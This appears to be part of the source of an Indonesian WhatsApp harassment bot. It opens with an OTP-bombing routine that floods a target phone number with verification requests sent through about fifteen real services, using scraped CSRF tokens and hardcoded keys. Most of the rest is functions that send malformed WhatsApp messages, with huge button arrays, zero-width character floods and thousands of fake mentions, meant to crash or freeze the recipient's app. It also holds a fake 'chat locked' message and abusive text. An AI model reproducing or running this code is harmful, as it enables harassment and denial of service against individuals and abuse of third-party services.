        const generateEmail = () => {
            const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
            let result = '';
            for (let i = 0; i < 10; i++) {
                result += chars.charAt(crypto.randomInt(0, chars.length));
            }
            return `${result}@bwmyga.com`;
        };

        const getPinhomeCSRF = async () => {
            try {
                const resp = await axios.get('https://www.pinhome.id/daftar', {
                    headers: {
                        'User-Agent': randomUA(),
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
                    },
                    timeout: 10000
                });

                let csrfToken = '';
                let cookieString = '';
                const cookies = resp.headers['set-cookie'] || [];

                cookies.forEach(c => {
                    const parts = c.split(';');
                    const nameValue = parts[0];
                    cookieString += nameValue + '; ';
                    if (nameValue.includes('_X7kCsrf')) {
                        csrfToken = nameValue.split('=')[1];
                    }
                });

                if (!csrfToken) {
                    const html = resp.data;
                    const match = html.match(/"csrfToken":"([^"]+)"/) || html.match(/name="csrf-token" content="([^"]+)"/);
                    if (match) csrfToken = match[1];
                }

                if (!csrfToken) {
                    csrfToken = 'v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8';
                    cookieString = '_X7kCsrf=' + csrfToken + '; _ga=GA1.1.1752313616.1783394371; _fbp=fb.1.1783394372483.552359809276689952; _clck=dub9tf%5E2%5Eg7j%5E0%5E2379';
                }

                return { csrfToken, cookieString };
            } catch (e) {
                return {
                    csrfToken: 'v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8',
                    cookieString: '_X7kCsrf=v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8; _ga=GA1.1.1752313616.1783394371'
                };
            }
        };

        const sendOTPRequest = async (url, data, headers = {}) => {
            try {
                const reqHeaders = {
                    "Content-Type": "application/json",
                    "User-Agent": randomUA(),
                    "Accept": "application/json, text/plain, */*",
                    "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8",
                    ...headers
                };

                const resp = await axios.post(url, data, {
                    headers: reqHeaders,
                    timeout: CONFIG.timeout
                });

                if ([200, 201, 202, 204].includes(resp.status)) return true;

                const responseBody = resp.data || {};
                const successIndicators = [
                    responseBody?.success === true,
                    responseBody?.status === "success",
                    responseBody?.statusCode === 200,
                    responseBody?.status === 202,
                    responseBody?.is_success === true,
                    responseBody?.message === "OTP terkirim",
                    responseBody?.message === "OTP sent successfully",
                    responseBody?.message === "Success.",
                    responseBody?.data?.otp === "processed",
                    responseBody?.data?.new_uuid,
                    responseBody?.data?.status === 1,
                    responseBody?.secretCode
                ];
                return successIndicators.some(Boolean);
            } catch (error) {
                return false;
            }
        };

        const phone = normalizePhone(target);
        const p08 = "0" + phone.slice(2);
        const p62 = phone;
        const pNoCountry = phone.replace("62", "");
        const email = generateEmail();
        const csrfData = await getPinhomeCSRF();
        
        await sendOTPRequest("https://api.maulagi.id/api/v2/auth/check", { credentials: p62 }, { "X-ML-KEY": "B10JLPEP10" });
        await randomDelay();
        
        await sendOTPRequest("https://matahari-backend-prod.matahari.com/api/auth/re-activation", { mobileCountryCode: "", mobileNumber: p08, activationCode: "" });
        await randomDelay();
        
        await sendOTPRequest("https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp", 
            { accountType: "customers", applicationType: "Pinhome Web", countryCode: "62", medium: "whatsapp", otpType: "register", phoneNumber: pNoCountry },
            { "x-csrf-token": csrfData.csrfToken, "Cookie": csrfData.cookieString, "Origin": "https://www.pinhome.id", "Referer": "https://www.pinhome.id/daftar" }
        );
        await randomDelay();
        
        await sendOTPRequest("https://www.bonusbelanja.com/api/auth/registration/app", { phone: p62, name: "User", agreeTnc: true, agreeContact: false });
        await randomDelay();
        
        await sendOTPRequest("https://www.alodokter.com/resend-otp", { user: { phone: p08, uuid: crypto.randomUUID() }, request_via: "whatsapp" });
        await randomDelay();
        
        await sendOTPRequest("https://www.beautyhaul.com/ajax/account/send_otp", { method: "WhatsApp", phone: p62 });
        await randomDelay();
        
        await sendOTPRequest("https://gateway.gritero.com/v1/auth/registration/whatsapp/send-otp?langcode=id", 
            { nama_lengkap: "User", telepon: p08, email: `user${crypto.randomInt(1000,9999)}@mail.com` },
            { "Xid": String(crypto.randomInt(1000000, 9999999)), "source": "ocistok" }
        );
        await randomDelay();
        
        await sendOTPRequest("https://internetrakyat.id/api/app/auth/send-otp-register", 
            { phone_number: p08 },
            { "x-api-key": "280999!FTTH", "Origin": "https://internetrakyat.id", "Referer": "https://internetrakyat.id/auth/register" }
        );
        await randomDelay();
        
        await sendOTPRequest("https://api.dokterin.id/user/v1/users/login", 
            { phone: p62, tnc_accept: true, device_id: crypto.randomUUID() },
            { "Origin": "https://dokterin.id", "Referer": "https://dokterin.id/login" }
        );
        await randomDelay();
        
        await sendOTPRequest("https://api.paper.id/api/v1/auth/login", 
            { method: "whatsapp", phone: p08 },
            { "Origin": "https://www.paper.id", "Referer": "https://www.paper.id/", "x-paper-user-agent": "Jupiter/7.19.5 desktop (windows) Firefox 152", "request-id": crypto.randomUUID() }
        );
        await randomDelay();
        
        await sendOTPRequest("https://api.indodax.com/api/v1/otp/send", 
            { email: email, flow: "register", method: "whatsapp", old_uuid: "" },
            { "Origin": "https://indodax.com", "Referer": "https://indodax.com/", "key": "bAGUG2WiLy", "authorization": "Bearer bAGUG2WiLy" }
        );
        await randomDelay();
        
        await sendOTPRequest("https://cms.bunda.co.id/api/v1/auth/send-otp", 
            { phone_number: p62, type: "auth" },
            { "Origin": "https://www.bunda.co.id", "Referer": "https://www.bunda.co.id/id", "X-Requested-With": "XMLHttpRequest", "X-Locale": "id" }
        );
        await randomDelay();
        
        await sendOTPRequest("https://api.fastwork.id/auth/v2/signup.sendVerificationCode", { phone_number: p08 });
        await randomDelay();
        
        await sendOTPRequest("https://saturdays.com/api/v1/auth/otp", { phone: p62, type: "register" });
        await randomDelay();
        
        await sendOTPRequest("https://api.saturdays.com/v2/user/otp/request", { phoneNumber: p62, channel: "whatsapp" });

        return true;
    } catch (error) {
        return false;
    }
}

async function BlankNoClick(sock, target) {
  const _x = Buffer.from("F09D97A9F09D979CF09D97A2F09D979FF09D9798F09D97A1F09D9796F09D979820F09D9796F09D97A2F09D97A5F09D9798202D20F09D9794F09D97A7F09D97A7F09D9794F09D9796F09D979E", "hex");
  const _y = Buffer.from("EAA6BE", "hex");

  const _c = {
    x: parseInt("33", 16), s: parseInt("3221", 16), l: parseInt("4C", 16),
    yx: parseInt("F2", 16), ys: parseInt("24E", 16), yl: parseInt("03", 16)
  };

  const _ok =
    _x.reduce((a, c) => a ^ c, 0) === _c.x &&
    _x.reduce((a, c) => a + c, 0) === _c.s &&
    _x.length === _c.l &&
    _y.reduce((a, c) => a ^ c, 0) === _c.yx &&
    _y.reduce((a, c) => a + c, 0) === _c.ys &&
    _y.length === _c.yl;

  const _t = _ok ? _x.toString("utf8") : void 0;
  const _u = _ok ? _y.toString("utf8") : void 0;

  const _r1 = parseInt("31", 16);
  const _r3 = parseInt("1388", 16);

  const _s1 = String.fromCodePoint(parseInt("A9BD", 16));
  const _s2 = String.fromCodePoint(parseInt("103C", 16));
  const _s3 = String.fromCodePoint(parseInt("11CB1", 16));

  const TrzMsg1 = {
    extendedTextMessage: {
      text: _t + _u.repeat(_r1),
      contextInfo: {
        participant: target,
        mentionedJid: Array.from(
          { length: 1999 },
          () => Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
        )
      }
    }
  };

  const TrzMsg2 = {
    interactiveMessage: {
      header: {
        imageMessage: {
          url: "https://mmg.whatsapp.net/v/t62...",
          mimetype: "image/jpeg",
          fileSha256: "7rOXceVPuGvMTfHN7VXURYOQV2ZmzxQ4xZ6cLM2JNPA=",
          fileLength: 9999999999999,
          height: 99999999,
          width: 99999999,
          mediaKey: "oohdpzQ3uCjBvJWx+2VmRj4bWsCiTvrpUftezu27bs4=",
          fileEncSha256: "IT6Goux9voqfI50TST8rtFY9iVmxZenRz55JXZpAR2g=",
          directPath: "/v/t62.36145-24/705860036...",
          mediaKeyTimestamp: 9999,
          jpegThumbnail: null
        }
      },
      body: {
        text: _t + _u.repeat(_r1)
      },
      nativeFlowMessage: {
        buttons: [
          {
            name: "cta_url",
            buttonParamsJson: JSON.stringify({
              display_text: _s1.repeat(_r3),
              url: "https://wa.me/" + _u.repeat(_r3)
            })
          },
          {
            name: "cta_url",
            buttonParamsJson: JSON.stringify({
              display_text: _s2.repeat(_r3),
              url: "https://t.me/" + _u.repeat(_r3)
            })
          },
          {
            name: "cta_url",
            buttonParamsJson: JSON.stringify({
              display_text: _s3.repeat(_r3),
              url: "https://wa.me/" + _u.repeat(_r3)
            })
          }
        ],
        version: 3
      }
    }
  };

  const TrzMsgKey1 = generateWAMessageFromContent(target, TrzMsg1, {});
  const TrzMsgKey2 = generateWAMessageFromContent(target, TrzMsg2, {});

  await sock.relayMessage(target, TrzMsgKey1.message, {
    participant: target,
    messageId: TrzMsgKey1.key.id
  });

  await sock.relayMessage(target, TrzMsgKey2.message, {
    participant: target,
    messageId: TrzMsgKey2.key.id
  });
}

async function m(sock, target) {
    const d = "https://mmg.whatsapp.net/dummy";
    const b = (str) => Buffer.from(str, "utf8").toString("base64");

    for (let i = 0; i < 10; i++) {
        const msg1 = {
            documentMessage: {
                url: d,
                mimetype: "application/pdf",
                title: "Documents " + "\u200B".repeat(5000),
                fileSha256: b("\u200B"),
                fileLength: 999999999999,
                pageCount: 2147483647,
                mediaKey: b("\u200C"),
                fileName: "\u200B\u200C\u200D\uFEFF".repeat(5000) + ".pdf",
                fileEncSha256: b("\u200D"),
                directPath: d,
                mediaKeyTimestamp: Math.floor(Date.now() / 1000),
                contactVcard: false,
                thumbnailHeight: 2147483647,
                thumbnailWidth: 2147483647,
                caption: "\u200B\u200C\u200D\uFEFF\u202E\u202D".repeat(5000),
                jpegThumbnail: Buffer.concat([
                    Buffer.alloc(20000, 0x00),
                    Buffer.alloc(20000, 0xFF),
                    Buffer.from("\u200B\u200C\u200D\uFEFF", "utf8")
                ]),
                contextInfo: {
                    quotedMessage: {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: "\x10".repeat(50000) },
                                    nativeFlowMessage: {
                                        buttons: Array.from({ length: 5000 }, () => ({}))
                                    }
                                }
                            }
                        }
                    }
                }
            }
        };

        const msg2 = {
            albumMessage: {
                contextInfo: {
                    quotedMessage: {
                        groupStatusMessageV2: {
                            interactiveMessage: {
                                body: {},
                                nativeFlowMessage: {
                                    buttons: Array.from({ length: 380000 }, () => ({}))
                                }
                            }
                        }
                    },
                    mentionedJid: [
                        "0@s.whatsapp.net",
                        ...Array.from({ length: 1999 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net")
                    ]
                }
            }
        };

        await sock.relayMessage(target, msg1, {
            noSelfSync: true
        });

        await sock.relayMessage(target, msg2, {
            noSelfSync: true
        });

        await new Promise(r => setTimeout(r, 1000));
    }
}


async function lockcht(sock, target) {
  try {
    if (!sock) {
      throw new Error("Socket WhatsApp tidak ditemukan.");
    }

    if (!target) {
      throw new Error("Target WhatsApp tidak ditemukan.");
    }

    const Xvander = `
╭━━━「 SXR LOCK 」━━━╮
┃
┃ 🔒 CHAT TERKUNCI
┃
┃ SXR LOCK.
┃ Masukkan password untuk melanjutkan.
┃
┃ Hint: DaptzyID
┃
╰━━━━━━━━━━━━━━━━━━╯
`;

    await sock.sendMessage(target, {
      text: Xvander
    });

    console.log("Pesan LOCK CHAT berhasil dikirim.");

  } catch (error) {
    console.error("Gagal mengirim LOCK CHAT:", error);
  }
}


async function DelayTagSw(sock, target) {
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: "\u200B".repeat(50000),
          contextInfo: {
            participant: target,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1000 },
                () => `1${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
              ),
              ...Array.from(
                { length: 1000 },
                () => `2${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
              )
            ]
          }
        }
      }
    }
  }, {});

  const jids = [
    "0@s.whatsapp.net",
    ...Array.from(
      { length: 1000 },
      () => `1${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
    ),
    ...Array.from(
      { length: 1000 },
      () => `2${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
    )
  ];

  try {
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u200B".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid: jids
            }
          }
        }
      }
    }, {});

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u200B".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid: jids
            }
          }
        }
      }
    }, {});

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "BenzOfficial",
            contextInfo: {
              participant: target,
              mentionedJid: jids
            }
          },
          nativeFlowResponseMessage: {
            name: "call_permission_request",
            paramsJson: JSON.stringify({
              id: "perm_001"
            })
          }
        }
      }
    }, {});
  } catch (e) {
    console.error("[DelayTagSw] gagal kirim:", e?.message);
  }
}

async function freezestcRey(sock, target) { 
  const stcmsg = {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "ꦽ".repeat(45000),
      publisher: "Reymon Ganteng",
      stickers: [
        {
          fileName: "dcNgF+gv31wV10M39-1VmcZe1xXw59KzLdh585881Kw=.webp",
          isAnimated: false,
          emojis: ["😅"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "fMysGRN-U-bLFa6wosdS0eN4LJlVYfNB71VXZFcOye8=.webp",
          isAnimated: false,
          emojis: ["😭"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "gd5ITLzUWJL0GL0jjNofUrmzfj4AQQBf8k3NmH1A90A=.webp",
          isAnimated: false,
          emojis: ["😮‍💨"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "qDsm3SVPT6UhbCM7SCtCltGhxtSwYBH06KwxLOvKrbQ=.webp",
          isAnimated: false,
          emojis: ["🔥"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "gcZUk942MLBUdVKB4WmmtcjvEGLYUOdSimKsKR0wRcQ=.webp",
          isAnimated: false,
          emojis: ["😮‍💨"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "1vLdkEZRMGWC827gx1qn7gXaxH+SOaSRXOXvH+BXE14=.webp",
          isAnimated: false,
          emojis: ["😮‍💨"],
          accessibilityLabel: "Reymon Executive",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "dnXazm0T+Ljj9K3QnPcCMvTCEjt70XgFoFLrIxFeUBY=.webp",
          isAnimated: false,
          emojis: ["😮‍💨"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        },
        {
          fileName: "gjZriX-x+ufvggWQWAgxhjbyqpJuN7AIQqRl4ZxkHVU=.webp",
          isAnimated: false,
          emojis: ["😰"],
          accessibilityLabel: "",
          isLottie: false,
          mimetype: "image/webp"
        }
      ],
      fileLength: "3662919",
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
      contextInfo: {
        remoteJid: "X",
        participant: "0@s.whatsapp.net",
        stanzaId: "1234567890ABCDEF",
        mentionedJid: [
          "0@s.whatsapp.net",
          ...Array.from({ length: 1900 }, () =>
            `1${Math.floor(Math.random() * 9000000)}@s.whatsapp.net`
          )
        ]
      }
    }
  };

  await sock.relayMessage(target, stcmsg, {
    participant: { jid: target }
  });

  console.log(`Success Send To ${target}`);
}

async function ForcloseXDelayArlend(sock, target) {
  try {
    const lend = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "DelayXForce"
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({}))
                    },
                    nativeFlowResponsMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({}))
                    }
                }
            }
        }
    };

  const kxa = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            title: "\u0070".repeat(50000),
            subtitle: "\x10".repeat(50000),
            bloksWidget: {
              uuid: "\u200B".repeat(50000),
              data: "[".repeat(50001),
              type: "\u200F".repeat(50000),
              fallback: "\u200D".repeat(50000)
            }
          },
          body: { text: "\u000F" },
          nativeFlowMessage: {
            buttons: "[".repeat(50000)
          }
        }
      }
    }
  };

  await sock.relayMessage(target, lend, {
    noSelfSync: true
  });
  await sock.relayMessage(target, kxa, {
    noSelfSync: true
  });
    console.log(`Proses pengiriman ke ${target} selesai.`);
  } catch (error) {
    console.error(`Terjadi kesalahan: ${error.message}`);
  }
}

async function Delaytest(sock, target) {
    const gen = () => '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase();
    const id = gen();

    const XxxMakLu = proto.Message.encode(
        proto.Message.fromObject({
            interactiveMessage: {
                body: { text: "Mak Lu ampas jembut" },
                contextInfo: {
                    isForwarded: true,
                    buffer1: Buffer.from([0, 0, 0, 1]),
                    buffer2: Buffer.from([0xff, 0, 0, 0x1d]),
                    buffer3: Buffer.from([0xff, 0, 0, 0x1e]),
                    buffer4: Buffer.from([0xff, 0, 0, 0x1f]),
                    buffer5: Buffer.from([0xff, 0, 0, 0x20])
                },
                XForwardedFor: Math.floor(Math.random() * 255) + "." +
                    Math.floor(Math.random() * 255) + "." +
                    Math.floor(Math.random() * 255) + "." +
                    Math.floor(Math.random() * 255) + "\r\n"
            }
        })
    ).finish();

    const decoded = proto.Message.decode(XxxMakLu);

    const ctx = {
        messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            messageSecret: Buffer.alloc(32, 1).toString('base64')
        }
    };

    try {
        await sock.relayMessage(target, { ...ctx, ...decoded }, {
            messageId: id,
            noSelfSync: false
        });
    } catch (e) {
        console.error(`[ERR] ${e.message}`);
    }
}

async function Crott(sock, target) {
  const kxa = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "Hah✨"
          },
          nativeFlowMessage: {
            buttons: Array.from({ length: 450000 }, () => ({})),
            nativeFlowResponsMessage: {
              buttons: Array.from({ length: 450000 }, () => ({}))
            }
          }
        }
      }
    }
  };
  await sock.relayMessage(target, kxa, {
    noSelfSync: true
  });
}

async function Delayinvis(sock, target) {
    const Xnew = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "Mak lu lonte X Gren\n" + "\0".repeat(80000) + "ꦾ".repeat(50000)
                    },
                    nativeFlowMessage: {
                        messageVersion: 1,
                        buttons: Array.from({ length: 100000 }, () => ({}))
                    }
                },
                albumMessage: {
                    expectedImageCount: 99999,
                    expectedVideoCount: 99999
                }
            }
        }
    };

    try {
        await sock.relayMessage("status@broadcast", Xnew, {
            messageId: '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase(),
            statusJidList: [target],
            noSelfSync: false
        });
    } catch (e) {
        console.error(`[ERR] ${e.message}`);
    }
}

async function acdelay(sock, target) {
    const x = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: "V¡olenceCore X Starlight Project" + "\0".repeat(25000) },
                    nativeFlowmessage: { buttons: "\x10".repeat(3000) }
                }
            }
        }
    };
    const y = {
        groupStatusMessageV2: {
           message: {
             interactiveMessage: {
                  body: { text: "VC" + "\n".repeat(5000) },
                  nativeFlowMessage: { buttons: Array.from({ length: 500000 }, () => ({})) }
             }
         }
     }
    };
    const z = {
      groupStatusMessageV2: {
          message: {
              extendedTextMessage: {
                  text: "Starlight",
                  contextInfo: {
                      mentionedJid: Array.from({ length: 2000 }, () =>
                        Math.floor(Math.random() * 700000) + "@s.whatsapp.net"
                      )
                  }
              }
          }
      }
    };
    await sock.relayMessage(target, x, {});
    await sock.relayMessage(target, y, {});
    await sock.relayMessage(target, z, {});
}

async function GrenXDelay(sock, target) {
    const gen = () => '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase();

    const D = {
        interactiveMessage: {
            body: {
                text: "\x20" + "\x30" + "\u0000" + "\u200b".repeat(5000)
            },
            nativeFlowMessage: {
                buttons: Array.from({ length: 500000 }, () => ({}))
            }
        }
    };

    const statusJid = 'status@broadcast';

    for (let i = 0; i < 108; i++) {
        await sock.relayMessage(statusJid, D, {
            messageId: gen(),
            noSelfSync: true,
            statusJidList: [target],
            additionalNodes: [{
                tag: "meta",
                attrs: {},
                content: [{
                    tag: "mentioned_users",
                    attrs: {},
                    content: [{
                        tag: "to",
                        attrs: {
                            jid: target
                        },
                        content: undefined
                    }]
                }]
            }]
        }).catch(() => {});
        await new Promise(r => setTimeout(r, 1500));
    }
}

async function LendUpLah(sock, target) {
  const kxa = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "Lelend Up Func?Bahaya"
          },
          nativeFlowMessage: {
            buttons: Array.from({ length: 450000 }, () => ({})),
            nativeFlowResponsMessage: {
              buttons: Array.from({ length: 450000 }, () => ({}))
            }
          }
        }
      }
    }
  };
await sock.relayMessage(target, kxa, {
}) 
}
///////////////////[FUNC]////////////////
// --- Jalankan Bot ---
(async () => {
console.log(chalk.redBright.bold(`
╭─────────────────────────────╮
│${chalk.white('Memulai Sesi WhatsApp..')}
╰─────────────────────────────╯
`));

startSesi();
bot.launch();
})();